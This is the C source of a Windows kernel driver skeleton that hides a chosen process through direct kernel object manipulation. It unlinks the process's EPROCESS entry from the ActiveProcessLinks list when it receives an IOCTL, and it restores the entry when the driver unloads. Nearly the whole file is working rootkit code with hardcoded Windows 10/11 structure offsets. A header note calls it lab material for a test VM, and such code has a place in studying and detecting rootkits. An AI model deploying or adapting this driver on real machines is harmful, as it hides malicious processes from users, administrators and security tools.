/*
 * proc_hide_dkom.c
 *
 * Windows kernel driver skeleton: hide a process by unlinking its EPROCESS
 * from the ActiveProcessLinks doubly-linked list (DKOM).
 *
 * Lab note: DKOM writes to kernel structures PatchGuard watches. On a real
 * box with PatchGuard this eventually bugchecks (CRITICAL_STRUCTURE_CORRUPTION,
 * 0x109). Run on a test VM / debug build where that's acceptable.
 *
 * Offsets are build-dependent. Values below match Windows 10/11 x64
 * (20H2 through current 23H2/24H2 builds):
 *   _EPROCESS.UniqueProcessId      0x440
 *   _EPROCESS.ActiveProcessLinks   0x448
 * Verify against the target kernel's public symbols:
 *   windbg> dt nt!_EPROCESS UniqueProcessId ActiveProcessLinks
 */

#include <ntddk.h>

#define DEVICE_NAME   L"\\Device\\ProcHideDkom"
#define SYMLINK_NAME  L"\\DosDevices\\ProcHideDkom"

#define IOCTL_HIDE_PROCESS \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

/* --- Build-dependent offsets: patch per target kernel --- */
#define OFFSET_UNIQUE_PROCESS_ID    0x440
#define OFFSET_ACTIVE_PROCESS_LINKS 0x448
/* ------------------------------------------------------- */

typedef struct _HIDDEN_PROCESS_ENTRY {
    PLIST_ENTRY ListEntry;   /* saved ActiveProcessLinks entry of hidden proc */
    HANDLE      Pid;
    BOOLEAN     Relinked;
} HIDDEN_PROCESS_ENTRY, *PHIDDEN_PROCESS_ENTRY;

static PDEVICE_OBJECT        g_DeviceObject = NULL;
static KSPIN_LOCK            g_Lock;
static HIDDEN_PROCESS_ENTRY  g_Hidden[64];
static ULONG                 g_HiddenCount = 0;

/*
 * Unlink a list entry, raw DKOM style.
 * Flink/Blink of the neighbors are patched so the entry drops out of
 * enumeration while remaining a valid self-linked node.
 */
static VOID
DkomUnlinkEntry(_Inout_ PLIST_ENTRY Entry)
{
    PLIST_ENTRY flink = Entry->Flink;
    PLIST_ENTRY blink = Entry->Blink;

    blink->Flink = flink;
    flink->Blink = blink;

    Entry->Flink = Entry;
    Entry->Blink = Entry;
}

/*
 * Re-insert a previously unlinked entry at the head of the active
 * process list so the process becomes visible again on unload.
 * Uses PsActiveProcessHead (exported on all NT builds).
 */
extern PLIST_ENTRY PsActiveProcessHead;

static VOID
DkomRelinkEntry(_Inout_ PLIST_ENTRY Entry)
{
    PLIST_ENTRY head = PsActiveProcessHead;

    Entry->Blink = head;
    Entry->Flink = head->Flink;
    head->Flink->Blink = Entry;
    head->Flink = Entry;
}

/*
 * Walk the active process list, find the EPROCESS whose UniqueProcessId
 * matches Pid, unlink it, record it for relink on unload.
 *
 * List walk: EPROCESS address = LIST_ENTRY address - OFFSET_ACTIVE_PROCESS_LINKS
 */
static NTSTATUS
HideProcessById(_In_ HANDLE Pid)
{
    KIRQL       oldIrql;
    PLIST_ENTRY head, current;
    NTSTATUS    status = STATUS_NOT_FOUND;

    KeAcquireSpinLock(&g_Lock, &oldIrql);

    head    = PsActiveProcessHead;
    current = head->Flink;

    while (current != head) {
        PEPROCESS process =
            (PEPROCESS)((PUCHAR)current - OFFSET_ACTIVE_PROCESS_LINKS);
        HANDLE    thisPid =
            *(PHANDLE)((PUCHAR)process + OFFSET_UNIQUE_PROCESS_ID);

        if (thisPid == Pid) {
            if (g_HiddenCount < ARRAYSIZE(g_Hidden)) {
                g_Hidden[g_HiddenCount].ListEntry = current;
                g_Hidden[g_HiddenCount].Pid       = Pid;
                g_Hidden[g_HiddenCount].Relinked  = FALSE;
                g_HiddenCount++;
            }
            DkomUnlinkEntry(current);
            status = STATUS_SUCCESS;
            break;
        }

        current = current->Flink;
    }

    KeReleaseSpinLock(&g_Lock, oldIrql);
    return status;
}

static VOID
RestoreHiddenProcesses(VOID)
{
    KIRQL oldIrql;
    KeAcquireSpinLock(&g_Lock, &oldIrql);
    for (ULONG i = 0; i < g_HiddenCount; i++) {
        if (!g_Hidden[i].Relinked) {
            DkomRelinkEntry(g_Hidden[i].ListEntry);
            g_Hidden[i].Relinked = TRUE;
        }
    }
    g_HiddenCount = 0;
    KeReleaseSpinLock(&g_Lock, oldIrql);
}

static NTSTATUS
DispatchCreateClose(_In_ PDEVICE_OBJECT DevObj, _Inout_ PIRP Irp)
{
    UNREFERENCED_PARAMETER(DevObj);
    Irp->IoStatus.Status      = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

static NTSTATUS
DispatchDeviceControl(_In_ PDEVICE_OBJECT DevObj, _Inout_ PIRP Irp)
{
    UNREFERENCED_PARAMETER(DevObj);
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS           status = STATUS_INVALID_DEVICE_REQUEST;
    ULONG_PTR          info   = 0;

    switch (stack->Parameters.DeviceIoControl.IoControlCode) {
    case IOCTL_HIDE_PROCESS: {
        if (stack->Parameters.DeviceIoControl.InputBufferLength <
            sizeof(HANDLE)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }
        HANDLE pid = *(PHANDLE)Irp->AssociatedIrp.SystemBuffer;
        status = HideProcessById(pid);
        break;
    }
    default:
        break;
    }

    Irp->IoStatus.Status      = status;
    Irp->IoStatus.Information = info;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

static VOID
DriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);

    RestoreHiddenProcesses();

    UNICODE_STRING symlink;
    RtlInitUnicodeString(&symlink, SYMLINK_NAME);
    IoDeleteSymbolicLink(&symlink);

    if (g_DeviceObject)
        IoDeleteDevice(g_DeviceObject);

    DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL,
               "ProcHideDkom: unloaded\n");
}

NTSTATUS
DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);

    NTSTATUS       status;
    UNICODE_STRING devName, symlink;

    KeInitializeSpinLock(&g_Lock);

    RtlInitUnicodeString(&devName, DEVICE_NAME);
    RtlInitUnicodeString(&symlink, SYMLINK_NAME);

    status = IoCreateDevice(DriverObject, 0, &devName,
                            FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN,
                            FALSE, &g_DeviceObject);
    if (!NT_SUCCESS(status)) {
        DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL,
                   "ProcHideDkom: IoCreateDevice failed 0x%X\n", status);
        return status;
    }

    status = IoCreateSymbolicLink(&symlink, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_DeviceObject);
        g_DeviceObject = NULL;
        return status;
    }

    DriverObject->MajorFunction[IRP_MJ_CREATE]         = DispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]          = DispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DispatchDeviceControl;
    DriverObject->DriverUnload                          = DriverUnload;

    DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL,
               "ProcHideDkom: loaded\n");
    return STATUS_SUCCESS;
}
